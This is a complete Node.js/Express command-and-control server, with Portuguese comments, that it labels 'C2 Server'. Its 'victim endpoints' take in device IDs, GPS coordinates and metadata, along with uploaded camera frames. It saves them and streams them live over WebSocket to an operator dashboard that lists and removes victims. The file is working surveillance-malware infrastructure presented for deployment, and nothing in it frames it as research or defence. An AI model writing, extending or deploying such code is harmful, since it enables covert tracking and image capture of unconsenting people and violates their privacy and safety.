const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const PORT = process.env.PORT || 3000;

// --- CONFIGURAÇÕES DE PASTA ---
// No Render, o diretório atual pode mudar, mas __dirname é seguro.
// Garantimos que as pastas existem antes de tentar gravar.
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(DATA_DIR, 'uploads');
const CLIENTS_DIR = path.join(DATA_DIR, 'clients');

[DATA_DIR, UPLOADS_DIR, CLIENTS_DIR].forEach(dir => {
    if (!fs.existsSync(dir)) {
        fs.mkdirSync(dir, { recursive: true });
    }
});

// --- MIDDLEWARES ---
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Rota Dedicada para o Dashboard do Admin
app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Log de rotas para debug
app.use((req, res, next) => {
    console.log(`${new Date().toISOString()} - ${req.method} ${req.url}`);
    next();
});

// --- ESTADO EM MEMÓRIA ---
const activeClients = new Map();

// --- WEBSOCKET SERVER ---
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

wss.on('connection', (ws, req) => {
    const clientIp = req.socket.remoteAddress;
    console.log(`[WS] Operador conectado de: ${clientIp}`);
    
    // Enviar estado inicial aos operadores
    const initialState = {
        type: 'INIT',
        clients: Array.from(activeClients.values())
    };
    ws.send(JSON.stringify(initialState));

    ws.on('message', (data) => {
        try {
            const msg = JSON.parse(data);
            // Lógica futura para comandos do admin
            console.log(`[WS] Comando recebido: ${msg.type}`);
        } catch (e) {
            console.error('[WS] Mensagem inválida do operador');
        }
    });

    ws.on('close', () => {
        console.log('[WS] Operador desconectado');
    });
});

// Função para notificar todos os operadores conectados
function broadcastToOperators(message) {
    const msg = JSON.stringify(message);
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(msg);
        }
    });
}

// --- ENDPOINTS DA VÍTIMA ---

// 1. Heartbeat/Telemetria
app.post('/api/telemetry', (req, res) => {
    const { id, coords, meta } = req.body;
    
    if (!id) {
        return res.status(400).json({ error: 'ID is required' });
    }

    const clientState = {
        id,
        lastSeen: Date.now(),
        coords,
        meta,
        isOnline: true
    };
    
    activeClients.set(id, clientState);
    
    // Salvar log simplificado (apenas metadados, não frames)
    const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
    let logs = [];
    if (fs.existsSync(logFile)) {
        try { logs = JSON.parse(fs.readFileSync(logFile, 'utf8')); } catch (e) { logs = []; }
    }
    logs.push({ timestamp: new Date().toISOString(), coords, meta });
    
    // Manter apenas os últimos 100 logs para evitar estouro de disco
    if (logs.length > 100) logs.shift();
    
    try {
        fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));
    } catch (e) {
        console.error(`Erro ao salvar log para ${id}:`, e.message);
    }

    // Notificar Dashboard
    broadcastToOperators({ 
        type: 'TELEMETRY', 
        clientId: id, 
        payload: clientState 
    });
    
    res.json({ status: 'ok' });
});

// 2. Upload de Frames
// Usamos express.raw para receber o binário diretamente
app.post('/api/stream/:clientId', express.raw({ type: 'application/octet-stream', limit: '50mb' }), (req, res) => {
    const { clientId } = req.params;
    const { timestamp } = req.query;
    
    if (!req.body || req.body.length === 0) {
        return res.status(400).json({ error: 'No data received' });
    }
    
    // Otimização: Em vez de salvar cada frame no disco (lento no Render),
    // podemos manter o último frame em memória se quisermos latência mínima.
    // Porém, para persistência, salvamos com um nome único.
    
    const fileName = `frame_${clientId}_${timestamp}.jpg`;
    const filePath = path.join(UPLOADS_DIR, fileName);
    
    try {
        fs.writeFileSync(filePath, req.body);
        
        // Limpeza simples: Manter apenas os últimos 50 frames por cliente
        // (Uma implementação mais robusta usaria um job agendado)
        const clientFrames = fs.readdirSync(UPLOADS_DIR)
            .filter(f => f.startsWith(`frame_${clientId}_`))
            .sort();
        
        if (clientFrames.length > 50) {
            // Apagar os mais antigos
            clientFrames.slice(0, clientFrames.length - 50).forEach(oldFrame => {
                fs.unlink(path.join(UPLOADS_DIR, oldFrame), (err) => {
                    if (err) console.error('Erro ao apagar frame antigo:', err.message);
                });
            });
        }

        // Notificar Dashboard
        broadcastToOperators({ 
            type: 'NEW_FRAME', 
            clientId, 
            url: `/uploads/${fileName}`,
            timestamp: parseInt(timestamp)
        });
        
        res.json({ status: 'ok', size: req.body.length });
    } catch (err) {
        console.error('Erro ao salvar frame:', err);
        res.status(500).json({ error: 'Failed to save frame' });
    }
});

// --- ENDPOINTS DO OPERADOR (DASHBOARD) ---

// Listar todos os clientes conhecidos
app.get('/api/clients', (req, res) => {
    res.json(Array.from(activeClients.values()));
});

// Limpar dados de um cliente
app.delete('/api/clients/:id', (req, res) => {
    const { id } = req.params;
    activeClients.delete(id);
    
    // Limpar logs
    const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
    if (fs.existsSync(logFile)) {
        fs.remove(logFile);
    }
    
    res.json({ status: 'deleted' });
});

// --- TRATAMENTO DE ERROS GLOBAL ---
app.use((err, req, res, next) => {
    console.error('Erro não tratado:', err.stack || err.message);
    res.status(500).json({ error: 'Internal Server Error', details: err.message });
});

// --- INICIALIZAÇÃO ---
server.listen(PORT, () => {
    console.log(`✅ C2 Server rodando na porta ${PORT}`);
    console.log(`📂 Pasta de dados: ${DATA_DIR}`);
    console.log(`📡 WebSocket ativo`);
});

// Prevenir crash por unhandled promise rejection
process.on('unhandledRejection', (reason, promise) => {
    console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});

// Prevenir crash por erro não capturado
process.on('uncaughtException', (err) => {
    console.error('Uncaught Exception:', err);
    // Em produção, você pode querer encerrar o processo aqui para o PM2/Render reiniciar
    // process.exit(1);
});
